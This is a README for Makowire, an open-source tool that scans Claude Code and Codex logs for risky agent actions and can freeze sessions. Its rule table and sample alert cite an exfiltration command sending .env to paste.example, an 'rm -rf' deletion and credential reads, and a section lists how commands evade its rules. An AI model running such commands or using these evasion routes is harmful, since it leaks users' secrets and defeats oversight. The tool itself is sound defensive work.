<img src="docs/banner.svg" width="100%" alt="Makowire: see what your AI coding tools really did. A red shark fin swims through the ocean.">

<p align="center">
  <a href="https://github.com/AdityaBelhekar/Makowire/actions/workflows/ci.yml"><img alt="Tests" src="https://img.shields.io/github/actions/workflow/status/AdityaBelhekar/Makowire/ci.yml?branch=main&label=tests&labelColor=152a66"></a>
  <img alt="Runs on Windows, Linux and macOS" src="https://img.shields.io/badge/runs_on-Windows,_Linux,_macOS-2459cf?labelColor=152a66">
  <img alt="Written in Rust" src="https://img.shields.io/badge/written_in-Rust-2459cf?labelColor=152a66">
  <a href="LICENSE"><img alt="Apache 2.0 licence" src="https://img.shields.io/badge/licence-Apache_2.0-2459cf?labelColor=152a66"></a>
</p>

You asked your AI to fix a test. It also opened a file with your passwords, and sent it to a website. Would you know?

**Claude Code** and **Codex** run commands, open files and delete things on your computer. They write down what they do, in logs nobody reads. Makowire reads them, tells you what looks wrong, and shows you the exact lines. If a Claude Code session worries you, you can freeze it, look into it, and let it continue.

**Makowire runs only on your computer.** No account, no uploads, and it never changes another tool's files.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/app-dark.png">
  <img src="docs/app-light.png" width="100%" alt="The Makowire app. An alert says: read a secret, then sent data to an outside site. Below it is every step, from the first prompt to the command that sent the file, what the alert doesn't prove, and what to do next.">
</picture>

<p align="center"><sub>The desktop app, which is still being built. These sessions are made up, and <code>mako demo</code> shows the same ones in your terminal.</sub></p>

## Try it

**[Download it](https://github.com/AdityaBelhekar/Makowire/releases/latest)** for Windows, macOS or Linux, unpack it, and open a terminal in the new folder:

```sh
./mako demo    # made-up sessions, nothing of yours
./mako scan    # your own, from the last 7 days
```

The files are not signed, so Windows or macOS may warn you. The download page says what to do.

Or build it yourself, with [Rust](https://rustup.rs) and a C compiler. Then `mako` works in every folder:

```sh
cargo install --git https://github.com/AdityaBelhekar/Makowire makowire --locked
```

An alert looks like this:

```text
[!!] HIGH    Read a secret, then sent data to an outside site
     alert 1b090764  MW-001  Claude Code, shop-api, session 5b1f0c2e
     2026-12-24 15:49:43  read shop-api/.env
     2026-12-24 15:49:43  curl sends data to paste.example
     Not proven: Makowire can't tell whether the secret was in what was sent.
     Next: Check what was sent. Replace the secret if it could be in there.
     Evidence: mako report 1b090764   Normal here? mako silence 1b090764
```

The first scan reads all your logs, so it can take from seconds to minutes. Later ones read only what is new. If another program on your computer is called `mako`, use `makowire`: it's the same one.

## What makes the fin come up

| Rule | It alerts when an agent | For example |
|---|---|---|
| **MW&#8209;001** | read a secret, then contacted an outside site | `curl -d @.env https://paste.example` |
| **MW&#8209;002** | destroyed something, or ran a download without looking at it | `rm -rf ~/photos` |
| **MW&#8209;003** | changed its own rules | an edit to `CLAUDE.md`, hooks or MCP servers |
| **MW&#8209;004** | worked without approval prompts | a session with full access |
| **MW&#8209;005** | read credentials outside the project | `~/.aws/credentials`, `gh auth token` |

An alert is a reason to look, not proof. Each one also says what it does *not* prove.

<details>
<summary>Exactly what counts as high or medium</summary>

- **MW-001** is high if the agent sent data. If it only contacted the site, it goes into one shared entry.
- **MW-002** is high for running a download without looking at it, erasing a disk, force-pushing, deleting the main branch on the server, shutting down Makowire or deleting its data, and deleting your whole project, home folder or drive. It is medium for any other folder outside the project.

</details>

## Freeze first, ask questions later

```text
$ mako suspend <session>    everything it started stops moving
$ mako report <session>     what it did, step by step
$ mako resume <session>     all fine? it carries on where it was
$ mako stop <session>       not fine? end it for good
```

Nothing happens behind your back. `suspend`, `stop`, `silence` and `purge` ask you to type a confirmation, and no alert ever triggers an action by itself.

Codex sessions can't be frozen, because Codex doesn't record which process they use.

<details>
<summary>All commands</summary>

```text
mako                 running sessions, recent alerts, source health
mako demo            try it on made-up sessions
mako scan            alerts from the last 7 days (--since 24h, 30d or all)
mako watch           print alerts as they happen
mako report <id>     what happened before and after an alert, or in a session
mako suspend <id>    freeze a session and everything it started
mako resume <id>     let it continue
mako stop <id>       end it for good
mako silence <id>    mark what caused an alert as normal in that project
mako sources         what Makowire can and can't see here
mako purge           erase everything Makowire has stored
mako feedback        rate your alerts, and save a file with counts only
```

`scan`, `sources` and `report` print JSON with `--json`. `scan` ends with exit code 0 for no alerts, 1 for alerts, and 2 if something could not be read.

</details>

## But my AI tool already asks for permission

It asks *before* one step, and after many pop-ups it's easy to just click yes. Makowire looks at what *really happened*, across all your sessions, including the ones where the pop-ups were off. Use both.

## How it works

```mermaid
flowchart LR
    A[Claude Code logs] --> C[Read only what is new]
    B[Codex logs] --> C
    C --> D[Check the rules]
    D --> E[Remove known secrets]
    E --> F[(Local database)]
    F --> G[Alerts and reports]
    G --> H{You decide}
    H --> I[Suspend, resume or stop]
```

- **It understands commands, it doesn't search for words.** Makowire follows pipes, variables, nested shells and `cd`, so `X=.env; cat $X` counts as reading a secret.
- **You can check the evidence.** A report compares each line with the original log, and says if it changed or is gone.
- **Big logs are fine.** A made-up 190 MB log took 13 seconds and at most 15 MB of memory on a Windows laptop.
- **Logs are treated as hostile.** An agent can write anything into them, so the tests feed Makowire damaged and malicious ones.

## What it can't see

**No alerts does not mean nothing went wrong.** Makowire reads logs after the fact. It can't stop a command before it runs, and it only reads while you run it. These get past the rules:

- Commands that are encoded, put together from variables, nested very deeply, or hidden in a script the agent runs.
- Anything a tool did not log, and logs deleted before Makowire read them.
- What MCP tools and web searches contact.
- The deletion of single named files outside the project.
- Codex actions whose code Makowire can't follow. They are kept, but the rules can't check them.
- Chats in a browser or phone app, and cloud sessions.

A program running under your account can change the logs or Makowire's database, or fake a terminal. It can also fake a session, so check the program names before you confirm `suspend` or `stop`. Makowire warns if they look wrong.

Suspending can't take back what was already sent or deleted. A session may lose its connection during a long pause.

## Your data

Makowire keeps its own copy of what it reads in one SQLite database, which only your user account can open. `mako sources` shows where it is. Known formats of keys and passwords are removed before anything is stored. **That does not catch every secret**, so look through a report before you share it.

Events are deleted after 90 days. Alerts and their evidence stay until you run `mako purge`. Set `MAKOWIRE_DIR` to keep the database somewhere else. If it is ever damaged, Makowire tells you and leaves the file alone: rename it and scan again.

## Desktop app

The app in the picture is version 0.2, and not finished. Test versions are on the [releases page](https://github.com/AdityaBelhekar/Makowire/releases), marked as pre-release. It uses the same rules and database as the command line. Along the top runs the wire: every event hangs below it, and alerts stand on it as fins. You can search every session, freeze, resume or end one and note why, and save a report. New alerts also appear as a notification while the window is open or minimised.

Or build it yourself:

```sh
git clone https://github.com/AdityaBelhekar/Makowire
cd Makowire/app
cargo run --release -- --demo    # made-up sessions
cargo run --release              # your own
```

It was tried on Windows 11 and on Arch Linux (in WSL). On macOS it builds and passes its tests, but nobody has opened it there yet.

<details>
<summary>Good to know, and how to build an installer</summary>

- On Windows, the window is drawn by Microsoft's WebView2, which sends Microsoft diagnostic data about itself. [Apps can't switch that off](https://learn.microsoft.com/microsoft-edge/webview2/concepts/data-privacy). If you don't want it, use the command line.
- Notifications name the project, but not the command or file. On Windows, the app stores its name for them in the registry, in `HKEY_CURRENT_USER\Software\Classes\AppUserModelId\dev.makowire.desktop`.

To build the installer for Windows (in Git Bash), the disk image for macOS, or the packages for Debian, Ubuntu and Arch Linux, with [Tauri's build tool](https://tauri.app) and Python:

```sh
cargo install tauri-cli --version 2.13.1 --locked
cd app
python ../scripts/licenses.py x86_64-pc-windows-msvc > target/THIRD-PARTY-LICENSES.txt    # or x86_64-unknown-linux-gnu, aarch64-apple-darwin
cargo tauri build --config installer.json -- --locked
```

It is not signed, so Windows and macOS warn about it. If WebView2 is missing, which is rare, the installer downloads it from Microsoft.

</details>

## Where it stands

Version 0.1 is the command line. [CHANGELOG.md](CHANGELOG.md) says what is in it. All tests pass on Windows, Linux and macOS, but nobody has used it on a real Mac. The log formats are not documented by their makers and can change at any time. `mako sources` shows how many records it did not understand.

**Want to help?**

- Try it for a few days and say what you think: [TESTING.md](TESTING.md)
- Fix or add something: [CONTRIBUTING.md](CONTRIBUTING.md)
- Found a security problem? Please follow [SECURITY.md](SECURITY.md) instead of opening an issue.

Copyright 2026 Aditya Belhekar. Free to use, change and share under the [Apache License 2.0](LICENSE).
